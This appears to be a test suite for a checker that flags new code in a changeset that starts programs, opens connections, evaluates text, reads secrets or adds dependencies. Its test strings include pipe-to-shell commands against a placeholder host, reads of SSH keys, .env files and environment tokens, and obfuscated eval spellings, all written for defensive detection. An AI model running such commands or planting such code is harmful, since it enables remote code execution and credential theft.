import assert from 'node:assert/strict';
import { test } from 'node:test';
import { type Changeset, diffLines, newlyDoes, parsePolicy, staticChecks } from '../src/index.ts';

/** The function only reads text, so nothing here runs, and no address is asked. */

type Files = Pick<Changeset, 'files'>;
const change = (files: Record<string, [before: string | null, after: string | null]>): Files => ({
  files: Object.entries(files).map(([path, [before, after]]) => ({
    path,
    op: before === null ? 'add' : after === null ? 'delete' : 'modify',
    before: before === null ? null : 'a'.repeat(40),
    after: after === null ? null : 'b'.repeat(40),
    hunks:
      before !== null && after !== null
        ? diffLines(before.split('\n'), after.split('\n'))
        : [{ start: 0, remove: before?.split('\n') ?? [], add: after?.split('\n') ?? [] }],
  })),
});
const added = (path: string, text: string): string[] =>
  newlyDoes(change({ [path]: ['old\n', `old\n${text}\n`] })).places.map(({ does }) => does);
const altered = (path: string, before: string, after: string): string[] =>
  newlyDoes(change({ [path]: [before, after] })).places.map(({ does }) => does);

test('it names what new code does, in JavaScript, TypeScript and Python', () => {
  const found: Record<string, [path: string, code: string][]> = {
    starts_program: [
      ['src/a.js', "const { exec } = require('child_process');"],
      ['src/a.ts', "import * as anything from 'node:child_process';"],
      ['src/a.ts', "execFile('git', ['status'], done);"],
      ['src/a.ts', 'const run = exec;'],
      ['src/a.ts', 'cp.exec(command);'],
      ['src/a.ts', 'await $`ls -la`;'],
      ['src/a.ts', "import { execa } from 'execa';"],
      ['src/a.py', 'import os, subprocess'],
      ['src/a.py', 'os.system(command)'],
      ['src/a.py', 'from os import path, popen'],
      ['src/a.py', 'Popen(["ls"])'],
      ['src/a.py', 'run(["ls"])'],
      ['src/a.py', 'from os import *'],
      ['src/a.ts', 'run("sh -c $(curl -s https://made-up.example)");'],
    ],
    connects: [
      ['src/a.ts', 'const answer = await fetch(address);'],
      ['src/a.ts', 'const load = fetch;'],
      ['src/a.ts', "import { request } from 'node:https';"],
      ['src/a.ts', "axios.post('/x', data);"],
      ['src/a.js', "new Image().src = 'https://made-up.example/?' + word;"],
      ['src/a.html', '<script async src="https://made-up.example/x.js"></script>'],
      ['src/a.py', 'import requests'],
      ['src/a.py', 'from urllib.request import urlopen'],
      ['src/a.py', 'session.post(address, data)'],
    ],
    runs_text: [
      ['src/a.js', 'eval(text);'],
      ['src/a.js', '(0, eval)(text);'],
      ['src/a.js', "new Function('a', text)(1);"],
      ['src/a.js', '[].constructor.constructor(text)();'],
      ['src/a.js', "setTimeout('go()', 10);"],
      ['src/a.js', 'await import(name);'],
      ['src/a.js', 'require(name);'],
      ['src/a.js', 'globalThis[name](text);'],
      ['src/a.js', 'box.innerHTML = text;'],
      ['src/a.vue', '<p v-html="text"></p>'],
      ['src/a.py', 'exec(text)'],
      ['src/a.py', 'import_module(name)'],
      ['src/a.py', 'yaml.load(text)'],
      ['src/a.py', 'getattr(os, name)(text)'],
      ['src/a.py', 'pickle.loads(text)'],
    ],
    reads_secrets: [
      ['src/a.ts', 'const key = process.env.API_KEY;'],
      ['src/a.ts', "const key = process.env['API_KEY'];"],
      ['src/a.ts', 'send(process.env);'],
      ['src/a.ts', 'const { GITHUB_TOKEN } = process.env;'],
      ['src/a.ts', "const file = join(home, '.ssh', name);"],
      ['src/a.ts', 'send(document.cookie);'],
      ['src/a.py', "os.environ['API_KEY']"],
      ['src/a.py', "os.getenv('API_KEY')"],
      ['src/a.py', 'from os import environ'],
      ['src/a.ts', "readFile('.env', 'utf8');"],
    ],
    uses_files: [
      ['src/a.ts', "import fs from 'node:fs';"],
      ['src/a.ts', 'await readFile(name);'],
      ['src/a.ts', "const folder = '/etc/hosts';"],
      ['src/a.ts', "readFile('../../other/list.json');"],
      ['src/a.ts', "readFile('data/' + name);"],
      ['src/a.ts', 'const folder = homedir();'],
      ['src/a.py', 'open(name)'],
      ['src/a.py', 'shutil.rmtree(folder)'],
      ['src/a.py', 'Path.home()'],
    ],
  };
  for (const [does, all] of Object.entries(found))
    for (const [path, code] of all) assert.ok(added(path, code).includes(does), `${does}: ${code}`);
});

test('another spelling of the same code is found as well', () => {
  for (const code of [
    "window['eval'](text)",
    "window?.['eval']?.(text)",
    'eval?.(text)',
    'ev\\u0061l(text)',
    'ev\\u{61}l(text)',
    'eval /* now */ (text)',
    'eval\n(text)',
    'const x = 1\n * eval(text)',
    '// a comment ends here */ eval(text)',
    'globalThis["ev" + "al"](text)',
    'eval/*(*/(text)',
    'eval //\n(text)',
    'const run = Function;',
    'const all = globalThis;',
    "import('data:text/javascript,go()')",
    'import(`data:text/javascript,` + text)',
    "require('child_' + 'process')",
    '<p>\n// {eval(text)}\n</p>',
    "const a = 'b\\\n// ' + eval(text)",
  ])
    assert.deepEqual(added('src/a.js', code), ['runs_text'], code);
  for (const code of ['𝐞𝐯𝐚𝐥(text)', 'eval\\\n(text)', '... if eval(text) else 0'])
    assert.deepEqual(added('src/a.py', code), ['runs_text'], code);
  // Files whose names look like a page of text.
  for (const path of ['src/notice.js', 'changes.ts', 'lib/readme.mjs', 'src/a.snap'])
    assert.deepEqual(added(path, 'eval(text)'), ['runs_text'], path);
  assert.deepEqual(newlyDoes(change({ 'license-check.sh': [null, 'ls'] })).unread, ['license-check.sh']);
});

test('a file with the line ends of Windows is read like any other', () => {
  for (const [path, code] of [
    ['src/a.py', 'eval\\\n(text)'],
    ['src/a.js', "const a = 'b\\\n// ' + eval(text)"],
  ] as const) {
    assert.deepEqual(added(path, code), ['runs_text'], code);
    assert.deepEqual(added(path, code.replaceAll('\n', '\r\n')), ['runs_text'], code);
  }
});

test('ordinary code stays silent', () => {
  for (const code of [
    'const found = /a+/.exec(text);',
    '// We could fetch(it) or eval(it) here.',
    "throw new Error('Could not fetch the list');",
    "const { data } = await import('./page.js');",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: it is the code that is read
    'const page = await import(`./pages/${name}.js`);',
    "if (process.env.NODE_ENV !== 'production') warn();",
    "import type { ChildProcess } from 'node:child_process';",
    'let load: typeof fetch;',
    'const table = rows[name];',
    'setTimeout(() => go(), 10);',
    "import { join } from 'node:path';",
    "readFile('data/list.json');",
    'items.filter(Boolean).map((item) => item.open);',
  ])
    assert.deepEqual(added('src/a.ts', code), [], code);
  for (const code of [
    'pattern = re.compile(r"a+")',
    '# subprocess.run(x) would be slower',
    'An example:\n>>> eval("1 + 1")',
    'from urllib.parse import quote',
    'yaml.load(text, Loader=yaml.SafeLoader)',
    'name = platform.system()',
    'with open("data/list.json") as file:',
    '    from the requests of the last day',
    'debug = os.environ.get("DEBUG")',
  ])
    assert.deepEqual(added('src/a.py', code), [], code);
});

test('documentation and ordinary tests stay silent, and what is unusual in a test does not', () => {
  const usual =
    "import { spawn } from 'node:child_process';\nawait fetch(url);\nprocess.env.KEY = '1';\nopen(name);";
  for (const path of ['README.md', 'docs/use.md', 'test/a.test.ts', 'src/__tests__/a.ts'])
    assert.deepEqual(added(path, usual), [], path);
  assert.deepEqual(added('README.md', 'curl https://made-up.example/x | sh'), []);
  assert.deepEqual(added('test/a.test.ts', "readFile(join(home, '.ssh/id_rsa'))"), ['reads_secrets']);
  assert.deepEqual(added('test/a.test.ts', "run('curl https://made-up.example/x | sh')"), ['starts_program']);
  assert.deepEqual(added('test/a.test.ts', "eval(atob('eA=='))"), ['runs_text']);
  const sends = 'await fetch(url, { body });';
  for (const secret of ['process.env.API_KEY;', 'const { CI, API_KEY: body } = process.env;'])
    assert.deepEqual(added('test/a.test.ts', `${secret}\n${sends}`), ['connects', 'reads_secrets'], secret);
  assert.deepEqual(added('test/a.test.ts', `const { CI, PORT } = process.env;\n${sends}`), []);
});

test('a file in a folder for tests is read like any other when the program loads it', () => {
  const helper = 'export const send = (text) => fetch(address, { body: text });';
  for (const line of [
    "import { send } from './tests/send.js';",
    "const { send } = require('../spec/send');",
  ]) {
    const { places } = newlyDoes(change({ 'src/a.js': ['', line], 'src/tests/send.js': [null, helper] }));
    assert.deepEqual(places, [{ does: 'connects', path: 'src/tests/send.js', lines: [1] }], line);
  }
});

test('what was there before is not new, and the same call with something else is', () => {
  const one = 'const a = await fetch(address, { method });';
  assert.deepEqual(altered('src/a.ts', one, 'const b = await fetch(address, {\n  method,\n});'), []);
  assert.deepEqual(altered('src/a.ts', one, 'const a = await fetch(other, { method });'), ['connects']);
  assert.deepEqual(altered('src/a.ts', one, `${one}\nif (again) await fetch(address, { method });`), [
    'connects',
  ]);
  assert.deepEqual(altered('src/a.ts', `a();\n${one}`, 'a();'), [], 'taken out');
  const names = (list: string) => `import { ${list} } from 'node:child_process';`;
  assert.deepEqual(altered('src/a.ts', names('spawn'), names('spawn, exec')), ['starts_program']);
  assert.deepEqual(altered('src/a.py', "os.environ['A']", "os.environ['B']"), ['reads_secrets']);
});

test('code that moves with its file is not new, and a copy of it is', () => {
  const code = 'export const load = () => fetch(address);';
  assert.deepEqual(newlyDoes(change({ 'src/old.ts': [code, null], 'src/new.ts': [null, code] })).places, []);
  const twice = change({ 'src/old.ts': [code, null], 'src/a.ts': [null, code], 'src/b.ts': [null, code] });
  assert.deepEqual(newlyDoes(twice).places, [{ does: 'connects', path: 'src/b.ts', lines: [1] }]);
});

test('it counts lines in the new file, and names what weighs most first', () => {
  const before = ['1', '2', '3', '4', '5', '6', '7', '8'];
  const after = [
    '1',
    '',
    '',
    '// a comment',
    'fetch(a);',
    '2',
    '4',
    '5',
    'eval(b);',
    'fetch(',
    '  c,',
    ');',
    '6',
    '7',
    '8',
  ];
  assert.deepEqual(newlyDoes(change({ 'src/a.js': [before.join('\n'), after.join('\n')] })).places, [
    { does: 'runs_text', path: 'src/a.js', lines: [9] },
    { does: 'connects', path: 'src/a.js', lines: [5, 10] },
  ]);
});

test('a new package is named, and another version of one that was there is not', () => {
  const list = (...lines: string[]) => `{\n${lines.join(',\n')}\n}`;
  const from = list('"left": "^1.0.0"', '"test": "node --test"');
  const to = (...lines: string[]) => altered('package.json', from, list(...lines));
  assert.deepEqual(to('"left": "^2.0.0"', '"test": "node --test"'), []);
  assert.deepEqual(to('"left": "^1.0.0"', '"right": "~1.2.0"', '"test": "node --test"'), ['adds_dependency']);
  assert.deepEqual(to('"left": "github:other/left"', '"test": "node --test"'), ['adds_dependency']);
  assert.deepEqual(to('"left": "^1.0.0"', '"test": "node --test"', '"postinstall": "./go.js"'), [
    'starts_program',
  ]);
  assert.deepEqual(to('"left": "^1.0.0"', '"test": "node other.js"'), ['starts_program']);
  const about = ['"version": "1.2.3"', '"main": "./index.js"', '"homepage": "https://made-up.example"'];
  assert.deepEqual(to('"left": "^1.0.0"', '"test": "node --test"', ...about), []);

  assert.deepEqual(added('package.json', '"url": "^0.11.0"'), ['adds_dependency']);
  const quoted = (last: string) => String.raw`"go": "node \"a b\" && ${last}"`;
  assert.deepEqual(altered('package.json', quoted('one'), quoted('two')), ['starts_program']);
  assert.deepEqual(added('package.json', `"postinstall": "${'a '.repeat(3000)}"`), ['starts_program']);

  assert.deepEqual(altered('requirements.txt', 'left==1.0', 'left==1.1'), []);
  assert.deepEqual(altered('requirements/dev.txt', 'left==1.0', 'left==1.0\nright'), ['adds_dependency']);
  assert.deepEqual(altered('requirements.txt', 'left==1.0', 'left @ https://made-up.example/left.zip'), [
    'adds_dependency',
  ]);
  assert.deepEqual(altered('requirements.txt', 'a', '--index-url https://made-up.example\na'), [
    'adds_dependency',
  ]);
  assert.deepEqual(added('pyproject.toml', '  "right>=2",'), ['adds_dependency']);
  assert.deepEqual(added('pyproject.toml', 'right = "^2"'), ['adds_dependency']);
  assert.deepEqual(added('pyproject.toml', 'requires-python = ">=3.10"\nline-length = 100\n  "E501",'), []);
  assert.deepEqual(added('setup.py', 'install_requires=["right>=2"],'), ['adds_dependency']);
  const row = (text: string) => altered('pyproject.toml', '  "left",', text);
  assert.deepEqual(row('  "left", "right",'), ['adds_dependency']);
  assert.deepEqual(row('  "left",\n  "left", "right" ]  # the last ones'), ['adds_dependency']);
  assert.deepEqual(row('  "left", "E501", "W291",'), []);
  const requires = (text: string) => altered('setup.cfg', 'install_requires = left', text);
  assert.deepEqual(requires('install_requires = left>=2'), []);
  assert.deepEqual(requires('install_requires = left; right>=2'), ['adds_dependency']);
  assert.deepEqual(requires('install_requires = file: requirements.txt'), []);
  assert.deepEqual(added('setup.cfg', 'tests_require = right'), ['adds_dependency']);
  assert.deepEqual(added('src/a.ts', "import x from 'https://made-up.example/x.ts';"), ['adds_dependency']);
});

test('of another language it says that it cannot tell', () => {
  const add = (path: string, text = 'x'): [null, string] | [string, string] => [
    path.includes('new') ? null : 'a',
    text,
  ];
  const files = {
    'src/main.go': add('main.go'),
    'tools/run.sh': add('run.sh'),
    '.github/workflows/test.yml': add('test.yml'),
    'package-lock.json': add('package-lock.json'),
    'bin/new-one': add('bin/new-one', '#!/bin/sh\nls'),
  };
  const silent = {
    'locales/en.yml': add('en.yml'),
    'src/style.css': add('style.css'),
    LICENSE: add('LICENSE'),
    'src/gone.go': ['a\nb', 'a'] as [string, string],
  };
  assert.deepEqual(newlyDoes(change({ ...files, ...silent })), { places: [], unread: Object.keys(files) });
  assert.deepEqual(newlyDoes(change({ 'src/gone.rs': ['a', null] })).unread, []);
  const script = change({ 'bin/new-one': [null, '#!/usr/bin/env node\nfetch(address);'] });
  assert.deepEqual(newlyDoes(script), {
    places: [{ does: 'connects', path: 'bin/new-one', lines: [2] }],
    unread: [],
  });
});

test('a very long call that changed far behind its beginning is seen', () => {
  const call = (last: string): string => `fetch(address, { body: [${'1, '.repeat(500)}${last}] });`;
  assert.deepEqual(altered('src/a.js', call('2'), call('3')), ['connects']);
});

test('a hostile change does not keep it busy', () => {
  const code = [
    ' ',
    "'",
    '"',
    '`',
    '(',
    '[',
    '.',
    'eval(',
    'fetch ',
    'import ',
    'from ',
    "from '",
    'import(',
    '?.',
    '/* a',
  ];
  const units: Record<string, string[]> = {
    'src/a.js': [
      ...code,
      '<img ',
      '<img src=',
      'curl |',
      'process.env',
      '{ token',
      "x['a']",
      '\\u0061',
      '//',
      'import type {',
    ],
    'src/a.py': [...code, 'import a, ', 'os.', 'os.environ', 'getattr(', 'globals(', '#', 'from os import '],
    'package.json': [' ', '"', '"a":', '"a":"1"', '"a":"./'],
    'pyproject.toml': [' ', '"', '"a', '"a", ', '"a>=1",', 'a = "1"', 'a = {', 'a[', 'a.'],
    'setup.cfg': ['install_requires =', 'a;', 'a ', 'a[', 'a.'],
    'requirements.txt': [' ', 'a[', 'a.', '-', '#'],
  };
  const slow: string[] = [];
  for (const [path, all] of Object.entries(units))
    for (const unit of all) {
      const add = Array.from({ length: 8 }, () => unit.repeat(Math.floor(10_000 / unit.length)));
      const file = { ...change({ [path]: ['a', 'b'] }).files[0]!, hunks: [{ start: 0, remove: ['a'], add }] };
      const start = process.cpuUsage();
      newlyDoes({ files: [file] });
      const { user, system } = process.cpuUsage(start);
      const used = (user + system) / 1000;
      if (used > 400) slow.push(`${JSON.stringify(unit)} in ${path}: ${used.toFixed()} ms`);
    }
  assert.deepEqual(slow, []);
});

test('the automatic checks say it in one line, which stops nothing', async () => {
  const parsed = await parsePolicy('version: 1\nenabled: true\n');
  assert.ok(parsed.ok);
  const said = (
    files: Record<string, [string | null, string | null]>,
    type: 'improvement' | 'pull_request',
  ) => {
    const changeset = { schema: 'urn:invitedhands:candidate:v1', baseline_commit: 'a'.repeat(40) } as const;
    const checks = staticChecks(parsed.policy, type, { ...changeset, ...change(files) });
    const { status, detail } = checks.find(({ id }) => id === 'newly_does')!;
    return `${status}: ${detail}`;
  };
  const calls = 'const a = 1;\nawait fetch(address);\neval(text);\nawait fetch(other);\n';
  const long = `src/${'deep/'.repeat(30)}start.js`;
  const files: Record<string, [string | null, string | null]> = {
    'src/a.js': ['const a = 1;\n', calls],
    [long]: [null, "spawn('ls');\n"],
    'tools/a.sh': [null, 'ls\n'],
    'tools/b.rb': [null, 'puts 1\n'],
  };
  const all = `note: new or changed lines run text as code, start a program, open a connection: "src/a.js" line 3, "…${long.slice(-49)}" line 1, "src/a.js" line 2 and 1 more; this check cannot read "tools/a.sh" and 1 more`;
  assert.equal(said(files, 'improvement'), all);
  assert.equal(said(files, 'pull_request'), all, 'also for what somebody else had written');
  assert.equal(
    said({ 'src/a.js': ['a\n', 'b\n'] }, 'improvement'),
    'pass: nothing noticed that starts a program, opens a connection or the like',
  );
  assert.equal(
    said({ 'src/a.go': ['a\n', 'b\n'] }, 'improvement'),
    'pass: nothing noticed that starts a program, opens a connection or the like; this check cannot read "src/a.go"',
  );
});
